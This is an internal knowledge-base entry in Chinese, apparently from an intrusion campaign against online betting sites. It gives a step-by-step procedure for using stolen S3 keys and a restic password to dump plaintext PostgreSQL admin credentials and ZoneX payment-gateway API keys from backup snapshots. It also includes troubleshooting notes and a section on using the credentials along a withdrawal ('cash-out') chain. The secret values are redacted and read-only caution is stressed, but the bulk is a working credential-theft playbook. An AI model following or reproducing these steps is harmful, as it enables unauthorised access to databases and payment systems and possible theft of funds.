# restic 备份快照内明文凭据（PG 管理员 / 支付网关 tenant）

## 0. 结论

- `bigbang-backups/goldoras` 快照的 `/root/.pg-365wins`（同族还有 `.pg-goldoras`、`.pg-maaxi`）是 shell 片段，
  明文 `export PGHOST/PGUSER/PGPASSWORD/PGDATABASE`，一个管理员账号覆盖 365winsdb / bigbetdb / maaxidb 三库。
- `bigbang-backups/winhouse` 快照的 `/root/.zonex_tenant28_apikey` 与 `/root/.zonex_tenant28_callbacktoken`
  是纯文本单行（64 位 / 56 位 hex），属 ZoneX 支付网关 tenant 28 的 API key 与回调校验 token —— 即第二条支付/出金集成凭据。
- 快照：winhouse `6e056ee7`、goldoras `2f0bea0e`，均 2026-11-10 CET。
- 全流程只读：`restic dump` / `restic ls --no-lock`，无写入、无资金操作。

> 与库内其他条目的分工：
> kb 1235 = S3 密钥是否有效、桶能否枚举、区域端点签名坑（对象面当时未证）；
> kb 1237 = 备份仓库接管与 dump 的通用手法；
> 本条 = 对象面已证：仓库里到底存了什么、怎么取、怎么判真伪。

## 1. 前置条件

1. 已控一台做过 Synology C2 备份的主机，且能读 `/root/c2-backup/` 下的
   `c2.env`（S3 AK/SK）与 `restic.pass`（仓库口令），通常 `640 root:root`。
2. 主机装有 `restic >= 0.16`（本例 0.16.4）。
3. 出网可达 `<region>.s3.synologyc2.net`；区域必须与备份脚本一致（本例 `eu-005`）。
4. 明确只读纪律：只用 `dump` / `ls`，`--no-lock` 必带；不做 put/delete，不触发任何资金动作。

## 2. 取凭据

```bash
ssh root@<BACKUP_HOST>

# 载入仓库凭据（set -a 让 c2.env 中变量自动导出）
set -a; . /root/c2-backup/c2.env; set +a
export RESTIC_PASSWORD_FILE=/root/c2-backup/restic.pass
B=s3:https://eu-005.s3.synologyc2.net/bigbang-backups

# ① 列快照，确认仓库可解
export RESTIC_REPOSITORY=$B/goldoras
restic snapshots --no-lock | tail -5

# ② 看目录，别猜路径
restic ls --no-lock latest /root | grep -E '/root/\.(pg|zonex)'

# ③ dump PG 连接片段
restic dump --no-lock latest /root/.pg-365wins; echo
# 期望回显（单行 shell export）：
# export PGHOST=localhost PGUSER=<user> PGPASSWORD="<REDACTED>" PGDATABASE=365winsdb

# ④ 同族文件：判断是否共用同一管理员口令 / 指向其他库
restic dump --no-lock latest /root/.pg-goldoras; echo
restic dump --no-lock latest /root/.pg-maaxi; echo

# ⑤ 支付网关 tenant 密钥（另一条出金集成凭据）
export RESTIC_REPOSITORY=$B/winhouse
restic dump --no-lock latest /root/.zonex_tenant28_apikey; echo        # 单行 64 位 hex
restic dump --no-lock latest /root/.zonex_tenant28_callbacktoken; echo # 单行 56 位 hex
```

## 3. 判据

| 观察 | 结论 |
|---|---|
| restic rc=0，文件正文为合法 `export KEY=VAL` 行 | 明文 PG 凭据成立 |
| 正文为单行纯 hex（无空白、无二进制乱码） | 明文 API key / token 成立 |
| 多个 `.pg-*` 文件 PGUSER 相同 | 同一管理员账号覆盖多库，影响面扩大 |
| `key4.db` 中 `nssPrivate` 行数为 0 | 阴性对照：排除浏览器保存的支付面板口令 |

阴性对照命令（本轮 6 个仓库 6/6 为 0）：

```bash
restic dump --no-lock latest /root/.pki/nssdb/key4.db > /tmp/key4.db 2>/dev/null && \
  sqlite3 /tmp/key4.db 'select count(*) from nssPrivate;'
```

## 4. 失败时的常见原因

1. `403 SignatureDoesNotMatch`：区域端点与仓库实际区域不一致。本环境必须 `eu-005`，写错区域不等于密钥失效（详见 kb 1235）。
2. `wrong password or no key found`：`restic.pass` 不是该仓库口令，或未通过 `RESTIC_PASSWORD_FILE` 传入。
3. `repository is already locked` / 写 lock 失败：忘了 `--no-lock`；object-lock + versioning 仓库严格禁止写。
4. `no such file`：路径猜错，先 `restic ls` 看清是文件还是目录。
5. `s3:` 前缀无法解析：restic 版本过旧，升级到 0.16+。
6. 浏览器凭据路线空手：`key4.db` 里 `nssPrivate=0` 是正常阴性，不要反复在 NSS 上耗预算。

## 5. 拿到之后怎么用（出金链路）

- PG：先只读验证连通与权限（`select current_user, version()`），再按需查支付/提现/通道配置/限额/风控阈值相关表；
  不要直接改库，不要用 `COPY TO PROGRAM` 之类破坏性手法。
- ZoneX tenant key：按其签名规范做**只读**余额/通道查询，确认 key 是否仍有效；任何代付/提现前必须确认授权与可回滚性。
- 对账与回调：`callbacktoken` 可用于验证回调来源，但伪造回调属于写操作，需单独取证。

## 6. 证据边界（必须如实写）

- 本条已证：备份快照内明文存放上述凭据，且可完整取回。
- 本条未证：PG 从当前网络是否可连、口令是否仍有效、ZoneX key 是否仍在用、能否真正发起代付/提现并到账。
- 因此定级为 info-leak（high），不得表述为“已打通出金”。
